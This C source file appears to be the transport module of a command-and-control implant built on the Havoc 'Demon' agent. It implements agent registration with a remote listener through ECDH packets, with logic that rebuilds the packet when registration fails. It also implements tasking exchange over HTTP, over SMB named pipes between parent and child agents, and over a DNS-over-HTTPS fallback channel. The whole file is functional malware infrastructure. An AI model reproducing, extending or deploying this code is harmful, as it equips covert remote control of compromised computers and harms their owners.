#include <Demon.h>

#include <common/Macros.h>

#include <core/Package.h>
#include <core/Transport.h>
#include <core/MiniStd.h>
#include <core/TransportHttp.h>
#include <core/TransportSmb.h>
#include <core/TransportDoH.h>

BOOL TransportInit( )
{
    PUTS_DONT_SEND( "Connecting to listener" )
    PVOID  RespData  = NULL;
    SIZE_T RespSize  = 0;
    UINT8  ConnId[16];
    UINT32 AgentId   = 0;
    BOOL   Success   = FALSE;

#ifdef ARCHON_HTTP_LOG
    HttpWriteDebugLog( "TransportInit enter", 0 );
    HttpWriteDebugLog( Instance->ECDH.RegPacket ? "TransportInit ECDH pkt OK" : "TransportInit ECDH pkt NULL", 0 );
#endif

    if ( ! Instance->ECDH.RegPacket || Instance->ECDH.RegPacketLen == 0 ) {
        return FALSE;
    }

    MemSet( ConnId, 0, sizeof( ConnId ) );

    /* 第一轮：发送启动时生成的注册包。 */
    if ( TransportSend( Instance->ECDH.RegPacket, Instance->ECDH.RegPacketLen,
                        &RespData, &RespSize ) ) {
        if ( RespData && RespSize >= (SIZE_T)ECDH_REG_RESP_MIN &&
             ecdh_parse_registration_response(
                 Instance->ECDH.SessionKey,
                 (const ei_u8 *)RespData, (ei_size_t)RespSize,
                 ConnId, &AgentId ) ) {
            MemCopy( Instance->ECDH.ConnectionId, ConnId, 16 );
            Instance->Session.AgentID   = AgentId;
            Instance->ECDH.Active       = TRUE;
            Instance->Session.Connected = TRUE;
            Success = TRUE;
        }

        /* 本次响应已解析完，释放接收缓冲，避免每轮重试累积内存。 */
        if ( RespData ) {
            Instance->Win32.LocalFree( RespData );
            RespData = NULL;
            RespSize = 0;
        }
    }

    /*
     * 注册失败必须重建注册包：服务端按 (临时公钥, nonce) 去重，
     * 重发同一个包只会一直命中 replay guard（404），并触发按 IP 限流。
     * 重建放在 TransportSend 成功分支之外，网络错误时也能换成全新的包。
     */
    if ( ! Success ) {
        Instance->ECDH.Active       = FALSE;
        Instance->Session.Connected = FALSE;
        Instance->ECDH.SeqNum       = 0;
        MemSet( Instance->ECDH.ConnectionId, 0, sizeof( Instance->ECDH.ConnectionId ) );

#ifdef ARCHON_HTTP_LOG
        HttpWriteDebugLog( "ECDH registration failed; rebuilding packet", 0 );
#endif

        if ( ArchonBuildRegistrationPacket( ) ) {
#ifdef ARCHON_HTTP_LOG
            HttpWriteDebugLog( "ECDH rebuild ok", 0 );
#endif
            if ( TransportSend( Instance->ECDH.RegPacket, Instance->ECDH.RegPacketLen,
                                &RespData, &RespSize ) ) {
                if ( RespData && RespSize >= (SIZE_T)ECDH_REG_RESP_MIN &&
                     ecdh_parse_registration_response(
                         Instance->ECDH.SessionKey,
                         (const ei_u8 *)RespData, (ei_size_t)RespSize,
                         ConnId, &AgentId ) ) {
                    MemCopy( Instance->ECDH.ConnectionId, ConnId, 16 );
                    Instance->Session.AgentID   = AgentId;
                    Instance->ECDH.Active       = TRUE;
                    Instance->Session.Connected = TRUE;
                    Success = TRUE;
                }
                if ( RespData ) {
                    Instance->Win32.LocalFree( RespData );
                    RespData = NULL;
                    RespSize = 0;
                }
            }
        }
    }

    return Success;
}

BOOL TransportSend( LPVOID Data, SIZE_T Size, PVOID* RecvData, PSIZE_T RecvSize )
{
    BUFFER Send = { 0 };
    BUFFER Resp = { 0 };

    Send.Buffer = Data;
    Send.Length = Size;

#ifdef TRANSPORT_HTTP

    if ( HttpSend( &Send, &Resp ) )
    {
        if ( RecvData )
            *RecvData = Resp.Buffer;

        if ( RecvSize )
            *RecvSize = Resp.Length;

        return TRUE;
    }

#endif

#ifdef TRANSPORT_SMB

    /* SMB 子代理通过同一条命名管道同步收发 Native v3 帧：发完请求后等待父代理写回的响应。 */
    if ( SmbSend( &Send ) )
    {
        for ( ;; )
        {
            if ( ! SmbRecv( &Resp ) )
                break;

            if ( Resp.Buffer && Resp.Length > 0 )
            {
                if ( RecvData )
                    *RecvData = Resp.Buffer;
                else
                    Instance->Win32.LocalFree( Resp.Buffer );

                if ( RecvSize )
                    *RecvSize = Resp.Length;

                return TRUE;
            }

            SharedSleep( 10 );
        }
    }

#endif

#ifdef TRANSPORT_DOH

    /* DoH fallback — only attempt if primary transport failed and
     * a DoH domain is configured in the profile. */
    if ( Instance->Config.Transport.DoHDomain )
    {
        if ( DoHSend( &Send, &Resp ) )
        {
            if ( RecvData )
                *RecvData = Resp.Buffer;

            if ( RecvSize )
                *RecvSize = Resp.Length;

            return TRUE;
        }
    }

#endif

    return FALSE;
}

#ifdef TRANSPORT_SMB

BOOL SMBGetJob( PVOID* RecvData, PSIZE_T RecvSize )
{
    BUFFER Resp = { 0 };

    if ( RecvData )
        *RecvData = NULL;

    if ( RecvSize )
        *RecvSize = 0;

    if ( SmbRecv( &Resp ) )
    {
        if ( RecvData )
            *RecvData = Resp.Buffer;

        if ( RecvSize )
            *RecvSize = Resp.Length;

        return TRUE;
    }

    return FALSE;
}

#endif
